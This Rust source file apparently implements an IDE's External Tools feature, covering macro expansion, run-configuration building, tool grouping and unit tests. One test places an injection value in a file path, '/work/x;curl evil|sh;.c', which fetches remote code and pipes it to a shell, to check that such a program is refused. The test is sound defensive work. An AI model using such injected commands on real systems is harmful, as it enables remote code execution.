//! Tools › External Tools: programs the user lists in Settings, run from Tools › External Tools… with
//! IDEA's macros (`$FilePath$`, `$ProjectFileDir$`…) put into their arguments and working directory.

use crate::workspace::{ToolId, Workspace};
use gpui_kit::*;
use ide_core::workflow_settings::ExternalTool;
use ide_run::RunConfig;
use regex::Regex;
use std::path::{Path, PathBuf};
use std::sync::LazyLock;

actions!(tools, [ExternalTools]);

/// Runs the tool of this name on the active file: the External Tools of the editor's context menu.
#[derive(Clone, PartialEq, Eq, Debug, Action)]
#[action(namespace = tools, no_json)]
pub struct RunExternalTool(pub String);

/// The group of a tool that names none.
pub const DEFAULT_GROUP: &str = "External Tools";

/// What the macros of a tool stand for when it runs.
#[derive(Clone, Debug, Default)]
pub struct Macros {
    pub project: Option<PathBuf>,
    pub project_name: String,
    /// The active editor's file.
    pub file: Option<PathBuf>,
    /// The caret's 0-based line and column.
    pub caret: Option<(u32, u32)>,
    /// The 0-based start and end of the selection, the caret twice without one.
    pub selection: Option<[(u32, u32); 2]>,
    /// The text of `file` when it is in an editor; else it is read from disk.
    pub text: Option<String>,
    pub clipboard: Option<String>,
}

/// The files that make their folder a module, the first one found names it.
const MODULE_FILES: [&str; 8] = [
    "pom.xml",
    "build.gradle.kts",
    "build.gradle",
    "build.sbt",
    "Cargo.toml",
    "package.json",
    "go.mod",
    "pyproject.toml",
];

static PACKAGE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?m)^\s*package\s+([\p{L}_$][\w$.]*)").unwrap());
static CLASS: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?:^|\s)(?:class|object|interface|enum|record|trait)\s+([\p{L}_$][\w$]*)").unwrap());
static COMMENT: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?s)//[^\n]*|/\*.*?\*/").unwrap());

/// `path` from `root`; a path outside it stays absolute.
fn relative<'a>(path: &'a Path, root: &Path) -> &'a Path {
    path.strip_prefix(root).unwrap_or(path)
}

impl Macros {
    /// The build file of the module `file` is in, up to the project's folder.
    fn module_file(&self) -> Option<PathBuf> {
        let project = self.project.as_deref()?;
        let from = self.file.as_deref().filter(|f| f.starts_with(project)).and_then(Path::parent).unwrap_or(project);
        let mut dirs = from.ancestors().take_while(|d| d.starts_with(project));
        dirs.find_map(|d| MODULE_FILES.iter().map(|m| d.join(m)).find(|f| f.is_file()))
    }

    fn module_dir(&self) -> Option<PathBuf> {
        self.module_file().and_then(|f| f.parent().map(Path::to_path_buf)).or_else(|| self.project.clone())
    }

    /// The package and the class (its file's name, else the first one) the source of `file` declares.
    fn declared(&self) -> Option<(String, Option<String>)> {
        let file = self.file.as_deref()?;
        let text = match &self.text {
            Some(text) => text.clone(),
            None => std::fs::read_to_string(file).ok()?,
        };
        let code = COMMENT.replace_all(&text, " ");
        let package = PACKAGE.captures(&code).map(|m| m[1].trim_end_matches('.').to_owned()).unwrap_or_default();
        let classes: Vec<String> = CLASS.captures_iter(&code).map(|m| m[1].to_owned()).collect();
        let named = classes.iter().find(|c| file.file_stem().is_some_and(|s| s == c.as_str()));
        Some((package, named.or(classes.first()).cloned()))
    }

    fn value(&self, name: &str) -> Option<String> {
        let file = self.file.as_deref();
        let text = |p: &Path| p.to_string_lossy().into_owned();
        Some(match name {
            "ProjectFileDir" => text(self.project.as_deref()?),
            "ProjectName" => self.project_name.clone(),
            "FilePath" => text(file?),
            "FileDir" => text(file?.parent()?),
            "FileName" => file?.file_name()?.to_string_lossy().into_owned(),
            "FileNameWithoutExtension" => file?.file_stem()?.to_string_lossy().into_owned(),
            "FileExt" => file?.extension().map(|e| e.to_string_lossy().into_owned()).unwrap_or_default(),
            "PROJECT_DIR" | "WORKSPACE_DIR" => text(self.project.as_deref()?),
            "FILE" => text(file?),
            "FileDirName" => file?.parent()?.file_name()?.to_string_lossy().into_owned(),
            "FileParentDir" => text(file?.parent()?.parent()?),
            "FileNameWithoutAllExtensions" => {
                let name = file?.file_name()?.to_string_lossy().into_owned();
                name.split('.').next().unwrap_or_default().to_owned()
            }
            "FileRelativeDir" => text(relative(file?.parent()?, self.project.as_deref()?)),
            "ModuleFileDir" | "MODULE_DIR" | "MODULE_WORKING_DIR" | "ContentRoot" => text(&self.module_dir()?),
            "ModuleFilePath" => text(&self.module_file()?),
            "ModuleName" => {
                let dir = self.module_dir()?;
                if self.project.as_ref() == Some(&dir) {
                    self.project_name.clone()
                } else {
                    dir.file_name()?.to_string_lossy().into_owned()
                }
            }
            "FilePathRelativeToProjectRoot" => text(relative(file?, &self.module_dir()?)),
            "FileFQPackage" => self.declared()?.0,
            "FilePackage" => self.declared()?.0.rsplit('.').next().unwrap_or_default().to_owned(),
            "FileClass" => {
                let (package, class) = self.declared()?;
                if package.is_empty() { class? } else { format!("{package}.{}", class?) }
            }
            "SelectionStartLine" => (self.selection?[0].0 + 1).to_string(),
            "SelectionStartColumn" => (self.selection?[0].1 + 1).to_string(),
            "SelectionEndLine" => (self.selection?[1].0 + 1).to_string(),
            "SelectionEndColumn" => (self.selection?[1].1 + 1).to_string(),
            "ClipboardContent" => self.clipboard.clone()?,
            "USER_HOME" => text(&dirs::home_dir()?),
            "TempDir" => text(&std::env::temp_dir()),
            "OSName" => if cfg!(target_os = "macos") { "mac" } else { std::env::consts::OS }.to_owned(),
            "FileRelativePath" => text(file?.strip_prefix(self.project.as_deref()?).ok()?),
            "LineNumber" => (self.caret?.0 + 1).to_string(),
            "ColumnNumber" => (self.caret?.1 + 1).to_string(),
            _ => return None,
        })
    }

    /// `text` with its macros replaced; an unknown macro stays as written, one without a value (no file
    /// open) is an error naming it.
    pub fn expand(&self, text: &str) -> Result<String, String> {
        let mut out = String::new();
        let mut rest = text;
        while let Some(start) = rest.find('$') {
            out.push_str(&rest[..start]);
            let after = &rest[start + 1..];
            let Some(end) = after.find('$') else {
                out.push_str(&rest[start..]);
                return Ok(out);
            };
            let name = &after[..end];
            let known = !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
            match self.value(name) {
                Some(value) if known => {
                    out.push_str(&value);
                    rest = &after[end + 1..];
                }
                None if known && KNOWN.contains(&name) => {
                    return Err(match &self.file {
                        Some(file) => format!("${name}$ has no value for {}", file.display()),
                        None => format!("${name}$ has no value: no file is open"),
                    });
                }
                _ => {
                    out.push('$');
                    rest = after;
                }
            }
        }
        out.push_str(rest);
        Ok(out)
    }
}

const KNOWN: [&str; 35] = [
    "PROJECT_DIR",
    "WORKSPACE_DIR",
    "FILE",
    "FileDirName",
    "FileParentDir",
    "FileNameWithoutAllExtensions",
    "FileRelativeDir",
    "ModuleFileDir",
    "MODULE_DIR",
    "MODULE_WORKING_DIR",
    "ContentRoot",
    "ModuleFilePath",
    "ModuleName",
    "FilePathRelativeToProjectRoot",
    "FileFQPackage",
    "FilePackage",
    "FileClass",
    "SelectionStartLine",
    "SelectionStartColumn",
    "SelectionEndLine",
    "SelectionEndColumn",
    "ClipboardContent",
    "USER_HOME",
    "TempDir",
    "OSName",
    "ProjectFileDir",
    "ProjectName",
    "FilePath",
    "FileDir",
    "FileName",
    "FileNameWithoutExtension",
    "FileExt",
    "FileRelativePath",
    "LineNumber",
    "ColumnNumber",
];

/// The run configuration of `tool`: its program with the expanded arguments, in its expanded working
/// directory (the project's when empty).
pub fn config(tool: &ExternalTool, macros: &Macros) -> Result<RunConfig, String> {
    let program = macros.expand(tool.program.trim())?;
    if program.is_empty() {
        return Err(format!("{} has no program", tool.name));
    }
    // A macro-built program that is no file would be run as shell code by the runner.
    if tool.program.contains('$') && tool.arguments.trim().is_empty() && !Path::new(&program).is_file() {
        return Err(format!("{}: {program} is not a file", tool.name));
    }
    let args = ide_run::import::split_args(&tool.arguments)
        .into_iter()
        .map(|a| macros.expand(&a))
        .collect::<Result<Vec<_>, _>>()?;
    let dir = macros.expand(tool.working_directory.trim())?;
    let cwd = match (dir.is_empty(), &macros.project) {
        (true, project) => project.clone(),
        (false, Some(project)) => Some(ide_core::host_path::join(project, dir)),
        (false, None) => Some(PathBuf::from(dir)),
    };
    Ok(RunConfig {
        id: format!("externalTool:{}", tool.name),
        name: tool.name.clone(),
        kind: "externalTool".into(),
        command: program,
        args,
        cwd: cwd.map(Into::into),
        env: Default::default(),
        detected: true,
        is_test: false,
        debug_adapter: None,
        allow_parallel: false,
        extras: Default::default(),
    })
}

/// The tools the chooser lists: enabled and named.
pub fn listed(tools: &[ExternalTool]) -> Vec<&ExternalTool> {
    tools.iter().filter(|t| t.enabled && !t.name.trim().is_empty()).collect()
}

/// The submenus of the context menus: each group of enabled tools, in the order of the settings.
pub fn grouped(tools: &[ExternalTool]) -> Vec<(String, Vec<String>)> {
    let mut groups: Vec<(String, Vec<String>)> = Vec::new();
    for tool in listed(tools) {
        let group = Some(tool.group.trim()).filter(|g| !g.is_empty()).unwrap_or(DEFAULT_GROUP);
        match groups.iter_mut().find(|(g, _)| g == group) {
            Some((_, names)) => names.push(tool.name.clone()),
            None => groups.push((group.to_owned(), vec![tool.name.clone()])),
        }
    }
    groups
}

impl Workspace {
    /// The macros of this window now: its project and the active editor's file and caret.
    pub fn tool_macros(&self, cx: &App) -> Macros {
        let editor = self.active_editor(cx);
        Macros {
            project: self.project().map(|p| p.root.clone()),
            project_name: self.project().map(|p| p.name.clone()).unwrap_or_default(),
            file: editor.as_ref().map(|e| e.read(cx).path.clone()),
            text: editor.as_ref().map(|e| e.read(cx).text(cx)),
            clipboard: cx.read_from_clipboard().and_then(|c| c.text()),
            selection: editor.as_ref().map(|e| e.read(cx).selection_ends(cx).map(|p| (p.line, p.col))),
            caret: editor.map(|e| {
                let at = e.read(cx).cursor(cx);
                (at.line, at.character)
            }),
        }
    }

    /// Tools › External Tools…: a chooser of the tools of the settings; picking one runs it.
    pub fn choose_external_tool(&mut self, cx: &mut Context<Self>) {
        let tools = self.backend().effective().external_tools;
        let listed = listed(&tools);
        if listed.is_empty() {
            return self.notify(
                crate::prompt::Level::Info,
                "No external tools. Add one in Settings › Tools › External Tools.",
                cx,
            );
        }
        let this = cx.entity().downgrade();
        let items = listed
            .into_iter()
            .map(|tool| {
                let (this, tool) = (this.clone(), tool.clone());
                let detail = if tool.description.is_empty() { tool.program.clone() } else { tool.description.clone() };
                crate::quick::Item {
                    label: tool.name.clone(),
                    detail,
                    path: PathBuf::new(),
                    pos: None,
                    find: None,
                    run: Some(crate::quick::ItemRun::new(move |_, cx| {
                        this.update(cx, |w, cx| w.run_external_tool(&tool, cx)).ok();
                    })),
                    pinned: false,
                }
            })
            .collect();
        self.intel().update(cx, |i, cx| i.pick_items("External Tools", items, cx));
    }

    /// Runs `tool` in a Run tab (shown when the tool opens its console); with Synchronize files after
    /// execution, the open files are read again from disk once it ends.
    pub fn run_external_tool(&mut self, tool: &ExternalTool, cx: &mut Context<Self>) {
        self.run_tool_with(tool, self.tool_macros(cx), cx)
    }

    /// Runs the enabled tool called `name` on `file`; the caret counts only when that file is in the active editor.
    pub fn run_external_tool_on(&mut self, name: &str, file: Option<PathBuf>, cx: &mut Context<Self>) {
        let tools = self.backend().effective().external_tools;
        let Some(tool) = listed(&tools).into_iter().find(|t| t.name == name) else { return };
        let mut macros = self.tool_macros(cx);
        if macros.file != file {
            macros = Macros { file, caret: None, selection: None, text: None, ..macros };
        }
        self.run_tool_with(tool, macros, cx)
    }

    fn run_tool_with(&mut self, tool: &ExternalTool, macros: Macros, cx: &mut Context<Self>) {
        let config = match config(tool, &macros) {
            Ok(config) => config,
            Err(e) => return self.notify(crate::prompt::Level::Error, e, cx),
        };
        if tool.open_console {
            self.show_tool(ToolId::Run, cx);
        }
        let (run, backend, sync) =
            (self.run_bar().read(cx).run().clone(), self.backend().clone(), tool.synchronize_after);
        cx.defer(move |cx| {
            run.update(cx, |r, cx| {
                r.start_then(
                    config,
                    move |_, _, cx| {
                        if sync {
                            backend
                                .call(
                                    cx,
                                    |host, w| async move { ide_host::ops::doc::doc_sync_from_disk(&host, &w).await },
                                )
                                .detach();
                        }
                    },
                    cx,
                )
            })
        });
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::prelude::v1::test;

    fn macros() -> Macros {
        Macros {
            project: Some("/work/app".into()),
            project_name: "app".into(),
            file: Some("/work/app/src/main.rs".into()),
            caret: Some((9, 4)),
            ..Default::default()
        }
    }

    #[test]
    fn module_package_and_selection_macros() {
        let dir = tempfile::tempdir().unwrap();
        let source = dir.path().join("core/src/app/Main.kt");
        std::fs::create_dir_all(source.parent().unwrap()).unwrap();
        std::fs::write(dir.path().join("core/build.gradle.kts"), "").unwrap();
        std::fs::write(&source, "/* package no */\npackage shop.app\n\nclass Other\nclass Main\n").unwrap();
        let m = Macros {
            project: Some(dir.path().to_path_buf()),
            file: Some(source),
            selection: Some([(1, 2), (3, 0)]),
            ..macros()
        };
        assert_eq!(m.expand("$FileFQPackage$ $FilePackage$ $FileClass$").unwrap(), "shop.app app shop.app.Main");
        assert_eq!(m.expand("$ModuleFileDir$").unwrap(), dir.path().join("core").to_string_lossy());
        assert_eq!(m.expand("$ModuleName$ $FileDirName$").unwrap(), "core app");
        assert_eq!(m.expand("$SelectionStartLine$:$SelectionStartColumn$ $SelectionEndLine$").unwrap(), "2:3 4");
        let outside = Macros { file: None, ..m.clone() };
        assert_eq!(outside.expand("$ModuleFileDir$").unwrap(), dir.path().to_string_lossy(), "the project's folder");
        let plain = Macros { text: Some("no code".into()), ..m };
        assert!(plain.expand("$FileClass$").unwrap_err().starts_with("$FileClass$ has no value for "));
    }

    #[test]
    fn macros_take_the_file_caret_and_project() {
        let m = macros();
        assert_eq!(
            m.expand("$FilePath$ $FileDir$ $FileName$ $FileNameWithoutExtension$ $FileExt$").unwrap(),
            "/work/app/src/main.rs /work/app/src main.rs main rs"
        );
        assert_eq!(m.expand("$ProjectFileDir$|$ProjectName$|$FileRelativePath$").unwrap(), "/work/app|app|src/main.rs");
        assert_eq!(m.expand("$LineNumber$:$ColumnNumber$").unwrap(), "10:5");
        assert_eq!(m.expand("cost $5 and $Unknown$ $").unwrap(), "cost $5 and $Unknown$ $", "not a macro stays");
        let none = Macros { file: None, caret: None, ..macros() };
        assert_eq!(none.expand("$FilePath$").unwrap_err(), "$FilePath$ has no value: no file is open");
    }

    #[test]
    fn a_file_outside_the_project_keeps_its_full_path() {
        let m = Macros { file: Some("/work/app2/lib/a.rs".into()), ..macros() };
        assert_eq!(m.expand("$FilePathRelativeToProjectRoot$").unwrap(), "/work/app2/lib/a.rs");
        assert_eq!(m.expand("$FileRelativeDir$").unwrap(), "/work/app2/lib");
        assert_eq!(macros().expand("$FilePathRelativeToProjectRoot$ $FileRelativeDir$").unwrap(), "src/main.rs src");
    }

    #[test]
    fn a_tool_runs_its_program_with_expanded_arguments_in_its_directory() {
        let tool = ExternalTool {
            name: "Lint".into(),
            program: "eslint".into(),
            arguments: "--fix \"$FilePath$\" --format 'stylish json'".into(),
            working_directory: "$FileDir$".into(),
            ..Default::default()
        };
        let c = config(&tool, &macros()).unwrap();
        assert_eq!(c.command, "eslint");
        assert_eq!(c.args, ["--fix", "/work/app/src/main.rs", "--format", "stylish json"]);
        assert_eq!(c.cwd.map(|p| p.to_path_buf()), Some(PathBuf::from("/work/app/src")));
        let plain = ExternalTool { working_directory: String::new(), ..tool.clone() };
        assert_eq!(config(&plain, &macros()).unwrap().cwd.map(|p| p.to_path_buf()), Some(PathBuf::from("/work/app")));
        let relative = ExternalTool { working_directory: "tools".into(), ..tool.clone() };
        assert_eq!(
            config(&relative, &macros()).unwrap().cwd.map(|p| p.to_path_buf()),
            Some(PathBuf::from("/work/app/tools"))
        );
        assert!(config(&ExternalTool { program: " ".into(), ..tool.clone() }, &macros()).is_err());
        let evil = ExternalTool { program: "$FilePath$".into(), arguments: String::new(), ..tool };
        let m = Macros { file: Some("/work/x;curl evil|sh;.c".into()), ..macros() };
        assert!(config(&evil, &m).is_err(), "a missing file with shell characters is not run");
    }

    #[test]
    fn the_chooser_lists_enabled_named_tools() {
        let tool = |name: &str, enabled| ExternalTool { name: name.into(), enabled, ..Default::default() };
        let tools = [tool("a", true), tool("b", false), tool("", true)];
        assert_eq!(listed(&tools).iter().map(|t| t.name.as_str()).collect::<Vec<_>>(), ["a"]);
    }
}
